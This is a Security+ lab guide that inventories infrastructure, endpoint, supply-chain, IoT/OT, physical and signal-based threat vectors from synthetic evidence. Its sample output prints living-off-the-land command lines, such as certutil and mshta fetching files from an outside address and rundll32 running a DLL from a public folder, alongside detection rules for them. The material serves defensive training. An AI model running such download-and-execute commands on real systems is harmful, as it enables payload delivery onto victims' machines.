# Lab 02-03 — Infrastructure, Endpoint, Supply-Chain, Physical and Signal-Based Threat Vectors

| Item | Value |
|---|---|
| Lab ID | `secplus-lab-02-03-infrastructure-endpoint-physical-signal-vectors` |
| Track / Module | Security — CompTIA Security+ — [02 Threats, Vulnerabilities, and Mitigations](../../README.md) |
| Level | 1 Fundamentals |
| Difficulty | Beginner |
| Estimated time | 120 minutes |
| Platforms | VirtualBox, Hyper-V, VMware Workstation, GNS3 (optional) |
| Requirements | Ubuntu 24.04 + Python 3 + scapy + tshark (all free) |
| Exam mapping | CompTIA Security+ SY0-801 — 2.3.f, 2.3.g, 2.3.h, 2.3.i, 2.3.j, 2.3.l, 2.3.m, 2.3.n, 2.3.o |
| Validation status | Static review — both scripts and tshark 4.2.2 were **run here**; section 10 is real output. Live GNS3 flows were not run |

> **Ethics.** The capture is synthetic and every address is a lab or documentation address. The physical walk-through
> in Task 7 is done only in a building you are authorised to assess, with the facility owner's written approval.

## 1. Objective

- Recognise the network-reachable vectors: **infrastructure devices** (SNMP, Telnet), **virtualized devices**
  (hypervisor management), **session keys**, and **remote access** (remote desktop, VNC, VPN).
- Explain the **endpoint** vectors: mobile devices, workstations, servers, tablets, *trusted* devices, and how
  **built-in / living-off-the-land tools** let an attacker blend in.
- Describe **supply-chain** vectors (third-party, MSP, logistics, SaaS), **malicious USB**, **IoT** (cameras, sensors,
  printers), **OT** (an unauthenticated Modbus write), **physical** (lock and key, access vestibule, access passes)
  and **signal-based** (Bluetooth, RF, NFC) vectors.

**Success criteria:** you identify all 11 network flows with tshark *before* running the mapper; you name the vector
and one control for every finding in section 10; your physical walk-through sheet has a finding (or "OK") for each
of the nine checks in Task 7.

## 2. Scenario

`corp.example.com` is preparing for its first external security assessment. The CISO wants an inventory of *how*
an attacker could get in, not yet of *what* is vulnerable. You get a short capture from the core switch SPAN port,
endpoint process events, a USB log, an RF/Bluetooth survey, the supplier register, and one hour in the building.

## 3. Required Devices

| Device | Role | Suggested image | Free option | Qty |
|---|---|---|---|---|
| ANALYST | Generates and classifies evidence | Ubuntu 24.04, `sudo apt install python3-scapy tshark` | Yes | 1 |
| SW1 | Lab segment | Hypervisor internal network or GNS3 switch | Yes | 1 |
| (optional) R1/SW2 | Reproduce SNMP/Telnet live in GNS3 | Any router/switch image you are licensed for | Depends on image | 0–2 |

## 4. Topology

The capture represents this (logical) estate; only ANALYST is built.

```mermaid
flowchart LR
    NET["Internet<br/>198.51.100.0/24, 203.0.113.0/24"] -->|"RDP 3389, IKE 500, MSP agent 443"| FW["Edge"]
    FW --- CORE(("Core switch<br/>SPAN to ANALYST"))
    CORE ---|"10.2.99.0/24 MGMT"| INFRA["R1 10.2.99.1 Telnet<br/>SW2 10.2.99.2 SNMP<br/>HV1 10.2.99.10 902<br/>VPN 10.2.99.5"]
    CORE ---|"10.2.10.0/24 USERS"| USERS["CL1, CL3 10.2.10.31 VNC<br/>ANALYST 10.2.10.50<br/>test host 10.2.10.66"]
    CORE ---|"10.2.40.0/24 IoT"| IOT["CAM1 .21 RTSP<br/>PRN1 .22 9100<br/>SENS1 .23 MQTT"]
    CORE ---|"10.2.50.0/24 OT"| OT["PLC1 10.2.50.10<br/>Modbus 502"]
    CORE ---|"10.2.100.0/24 SERVERS"| SRV["SRV1 .30 RDP<br/>RMM1 .40<br/>BROKER .50"]
```

## 5. IP Addressing Table

| Host | Address | Vector in the capture |
|---|---|---|
| R1 / SW2 | 10.2.99.1 / 10.2.99.2 | Infrastructure devices (Telnet, SNMP v2c) |
| HV1 | 10.2.99.10 | Virtualized device management (TCP 902) |
| VPN | 10.2.99.5 | VPN (IKE from 198.51.100.21) |
| SRV1 | 10.2.100.30 | RDP published to the Internet (from 198.51.100.20) |
| CL3 | 10.2.10.31 | VNC |
| RMM1 | 10.2.100.40 | MSP agent session from 203.0.113.80 |
| CAM1 / PRN1 / SENS1 | 10.2.40.21 / .22 / .23 | IoT camera, printer, sensor |
| BROKER | 10.2.100.50 | MQTT broker |
| PLC1 | 10.2.50.10 | OT controller |
| Test host | 10.2.10.66 | Internal source of most probes |

## 6. VLAN Table

| VLAN | Name | Subnet | Notes |
|---|---|---|---|
| 10 | USERS | 10.2.10.0/24 | Workstations |
| 40 | IOT | 10.2.40.0/24 | Should not reach servers except the broker |
| 50 | OT | 10.2.50.0/24 | Should be reachable only from the OT jump host — the capture shows a user VLAN host writing to it |
| 99 | MGMT | 10.2.99.0/24 | Infrastructure management |
| 100 | SERVERS | 10.2.100.0/24 | Servers |

## 7. Configuration Files

| File | Purpose |
|---|---|
| [scripts/gen_vectors_pcap.py](scripts/gen_vectors_pcap.py) | Writes `vectors.pcap` (38 packets, 11 flows) |
| [scripts/classify_vectors.py](scripts/classify_vectors.py) | Maps the pcap and the CSV evidence to Security+ vectors |
| [data/process-events.csv](data/process-events.csv) | Endpoint process events (workstation, server, tablet, mobile) |
| [data/usb-events.csv](data/usb-events.csv) | USB enumeration log |
| [data/rf-survey.csv](data/rf-survey.csv) | Bluetooth / RF / NFC survey |
| [data/suppliers.csv](data/suppliers.csv) | Supplier register (third-party, MSP, logistics, SaaS) |

## 8. Implementation Steps

1. **Install tools.** `sudo apt install -y python3-scapy tshark` and copy the lab folder to ANALYST.
2. **Generate the capture.** `python3 scripts/gen_vectors_pcap.py vectors.pcap`.
3. **Read it with tshark first.** `tshark -r vectors.pcap -q -z conv,tcp` lists the TCP conversations;
   `tshark -r vectors.pcap -Y "snmp || telnet || vnc || mqtt || mbtcp || isakmp"` decodes the protocols. Find the SNMP
   community (`tshark -r vectors.pcap -Y snmp -T fields -e snmp.community`) and the Modbus function code. Write your own
   vector table now.
4. **Run the mapper.** `python3 scripts/classify_vectors.py vectors.pcap data` and compare with your table.
   Mark which flows come from **outside** (RDP, IKE, MSP agent) — those are your remote-access and supply-chain entry
   points.
5. **Session keys.** During the review you also find `sslkeys.log` on a file share. Explain why a TLS key-log file (the
   `SSLKEYLOGFILE` format browsers write for debugging) is a network-based vector: anyone holding it and a capture can
   decrypt those sessions. Session keys must stay in memory, be ephemeral (forward secrecy) and never be written to
   shared storage.
6. **Endpoint, USB, signal and supply-chain evidence.** Read the four sections of the mapper output. For each line,
   answer: which endpoint type, is it a *trusted* device, which built-in tool is abused and why it evades simple
   allow lists, and which supplier control is missing.
7. **Physical walk-through (authorised building only).** Check and note: (1) server-room door uses a pin-tumbler lock
   — who holds keys and is there a key log? (2) master keys accounted for; (3) lock can be bypassed (gap, request-to-exit
   sensor reachable from outside); (4) access vestibule (mantrap) lets only one person through per badge; (5) vestibule
   interlock fails secure or fails open on power loss; (6) visitor access passes are visibly different, dated and
   collected; (7) employee passes show photo and are worn; (8) lost-pass procedure revokes within minutes; (9) the
   lobby badge reader uses 125 kHz cards (from `rf-survey.csv`) — cloneable.
8. **Summarise.** Produce a vector inventory: vector, evidence, exposed (external/internal), first control to apply.

## 9. Verification

| Check | Command | Expected |
|---|---|---|
| Capture size | `capinfos vectors.pcap` or the generator line | 38 packets |
| Protocol decode | tshark filter of Task 3 | SNMP get-request, Telnet, VNC 003.008, ISAKMP, MQTT Connect, Modbus Write Single Coil |
| External entry points | mapper "EXTERNAL" lines | exactly 3 (RDP, IKE, MSP agent) |
| Malicious USB | mapper "External media" | CL3 "Storage Device 64GB" enumerated as HID |
| Supplier gaps | mapper "Supply chain" | 4 suppliers with gaps; only crm-saas is complete |

## 10. Expected Output

Real output from this repository's run:

```text
wrote 38 packets / 11 flows to vectors.pcap
== Network evidence ==
    10.2.10.66 -> 10.2.99.2      161/udp SNMP             internal  network-based: infrastructure device
    10.2.10.66 -> 10.2.99.1       23/tcp Telnet           internal  network-based: infrastructure device
    10.2.10.66 -> 10.2.99.10     902/tcp hypervisor mgmt  internal  network-based: virtualized device
 198.51.100.20 -> 10.2.100.30   3389/tcp RDP              EXTERNAL  remote access: remote desktop
    10.2.10.66 -> 10.2.10.31    5900/tcp VNC              internal  remote access: VNC
 198.51.100.21 -> 10.2.99.5      500/udp IKE              EXTERNAL  remote access: VPN
  203.0.113.80 -> 10.2.100.40    443/tcp HTTPS            EXTERNAL  supply chain: managed service provider
    10.2.10.66 -> 10.2.40.21     554/tcp RTSP             internal  IoT: camera
    10.2.10.66 -> 10.2.40.22    9100/tcp PJL              internal  IoT: printer
    10.2.40.23 -> 10.2.100.50   1883/tcp MQTT             internal  IoT: sensor
    10.2.10.66 -> 10.2.50.10     502/tcp Modbus/TCP       internal  OT-based

== Endpoint evidence (living off the land) ==
CL1    workstation  trusted=yes   certutil -urlcache -split -f http://203.0.113.9/a.txt C:\Users\Public\a.txt
SRV1   server       trusted=yes   rundll32.exe C:\Users\Public\a.dll,Start
TAB1   tablet       trusted=no    mshta https://203.0.113.9/menu.hta

== External media ==
CL3: 'Storage Device 64GB' enumerated as a KEYBOARD (HID) -> malicious USB / keystroke injection

== Signal-based ==
Bluetooth  CONF-ROOM-SPEAKER      discoverable; legacy PIN pairing 0000      weak pairing (bluesnarfing/bluejacking)
RF         BADGE-READER-LOBBY     125 kHz proximity cards (no crypto)        cloneable badge (RF)
RF         GATE-REMOTE            fixed-code 433 MHz                         replayable code (RF)
NFC        VISITOR-PASS           NFC tag with plain-text employee ID        readable at close range (NFC skimming)

== Supply chain ==
msp-example            managed service provider   missing: mfa, access_review
cleanfleet-logistics   logistic provider          missing: contract_security_clause
payroll-saas.example.com SaaS provider              missing: access_review
hvac-vendor            third-party provider       missing: mfa, contract_security_clause, access_review

$ tshark -r vectors.pcap -Y "snmp || telnet || vnc || mqtt || rtsp || mbtcp || isakmp" -T fields -e frame.number -e ip.src -e ip.dst -e _ws.col.Protocol -e _ws.col.Info
1	10.2.10.66	10.2.99.2	SNMP	get-request 1.3.6.1.2.1.1.1.0
5	10.2.10.66	10.2.99.1	TELNET	Telnet Data ...
17	10.2.10.66	10.2.10.31	VNC	Server protocol version: 003.008
18	198.51.100.21	10.2.99.5	ISAKMP	Identity Protection (Main Mode)
34	10.2.40.23	10.2.100.50	MQTT	Connect Command
38	10.2.10.66	10.2.50.10	Modbus/TCP	   Query: Trans:     1; Unit:   1, Func:   5: Write Single Coil
```

RTSP (554) and PJL (9100) are not decoded by the display filter because the synthetic sessions carry only one request
each; the mapper finds them by port. That is also how real tools see services on non-standard ports — imperfectly.

## 11. Troubleshooting Scenarios

**Fault 1 — the mapper prints nothing for the network part.** *Cause to inject:* run the mapper on a capture taken
with a capture filter `host 10.2.10.50` (only ANALYST's own traffic). *Symptom:* empty "Network evidence". *Root
cause:* the SPAN/capture did not include the other VLANs; the tool can only classify what was captured. *Fix:* capture
on the mirror port without a host filter, or mirror the right VLANs (module 04 covers port mirroring).

**Fault 2 — a vector is hidden by a non-standard port.** *Inject:* edit `FLOWS` so VNC uses port 5901 → 8080 and
regenerate. *Symptom:* tshark shows it as HTTP-alt/TCP, the mapper skips it. *Root cause:* port-based classification
assumes standard ports. *Fix:* `tshark -d tcp.port==8080,vnc` (decode-as) or content-based detection
(`RFB 003.` banner).

**Fault 3 — "trusted" does not mean safe.** *Symptom:* the server SRV1 (trusted=yes) runs `rundll32` on a DLL from
`C:\Users\Public`. *Root cause:* trust was granted to the device, not to every action on it; living-off-the-land tools
are signed OS binaries that allow lists usually permit. *Fix:* behaviour-based EDR rules for LOLBins (certutil with
`-urlcache`, rundll32 from user-writable paths, mshta with URLs), and application control that restricts
script hosts.

## 12. Final Solution

| Finding | Vector (Security+) | First control |
|---|---|---|
| SNMP v2c `public`, Telnet on R1/SW2 | Network-based: infrastructure devices | SNMPv3 authPriv, SSH only, management VLAN ACL |
| Hypervisor TCP 902 reachable from users | Network-based: virtualized devices | Isolate hypervisor management network |
| `sslkeys.log` on a share | Network-based: session keys | Delete, forbid key logging in production, rotate affected sessions |
| RDP published to the Internet | Remote access: remote desktop | Put behind VPN/ZTNA with MFA; never expose 3389 |
| VNC on CL3 | Remote access: VNC | Remove or tunnel over SSH; strong auth |
| IKE from the Internet | Remote access: VPN | Expected — keep patched, MFA, certificate auth |
| MSP agent from 203.0.113.80; MSP has no MFA | Supply chain: managed service provider | Contractual MFA, just-in-time access, access reviews |
| Logistics / HVAC / payroll SaaS gaps | Supply chain: logistic, third-party, SaaS providers | Security clauses, access reviews, vendor assessment |
| certutil, rundll32, mshta; invoice.apk on mobile | Endpoint-based: workstation, server, tablet, mobile; built-in / LOTL tools; trusted devices | EDR behaviour rules, MDM, application control |
| "Storage Device" that is a keyboard | External media: malicious USB | USB device control (block new HID), awareness |
| RTSP camera, PJL printer, MQTT without TLS | IoT: cameras, printers, sensors | IoT VLAN with ACLs, firmware updates, TLS on MQTT |
| Modbus write from the user VLAN | OT-based | OT segmentation (only from the jump host), OT-aware IDS |
| Speaker with PIN 0000, 125 kHz badges, fixed-code gate remote, NFC visitor pass | Signal-based: Bluetooth, RF, NFC | Disable discoverability, migrate to encrypted smart cards, rolling-code remotes |
| Locks, vestibule, passes | Physical-based: lock and key, access vestibule, access passes | Key control, interlocked vestibule, dated visitor passes |

## 13. Lessons Learned

- A **threat vector** is the path; a **threat source/actor** is who uses it. Inventory paths first, then rank them.
- Remote-access services and supplier connections are the most common external entry points; they need MFA and
  monitoring above everything else.
- IoT and OT protocols (MQTT, Modbus) often have **no authentication at all** — segmentation is the main control.
- Physical and RF weaknesses (cloneable 125 kHz badges) undermine the best network controls.
- > **ملاحظة:** الأجهزة «الموثوقة» قد تُستغل بأدوات النظام نفسه (Living off the Land)، لذلك نراقب السلوك لا اسم البرنامج فقط.

## 14. Cleanup and Reset

- `rm -f vectors.pcap` and delete the copied lab folder.
- If you reproduced flows in GNS3, delete the project (*File → Delete project*) or revert the routers to their initial
  configuration.
- Hand back the physical walk-through notes to the facility owner and shred working copies that contain door or key
  details.
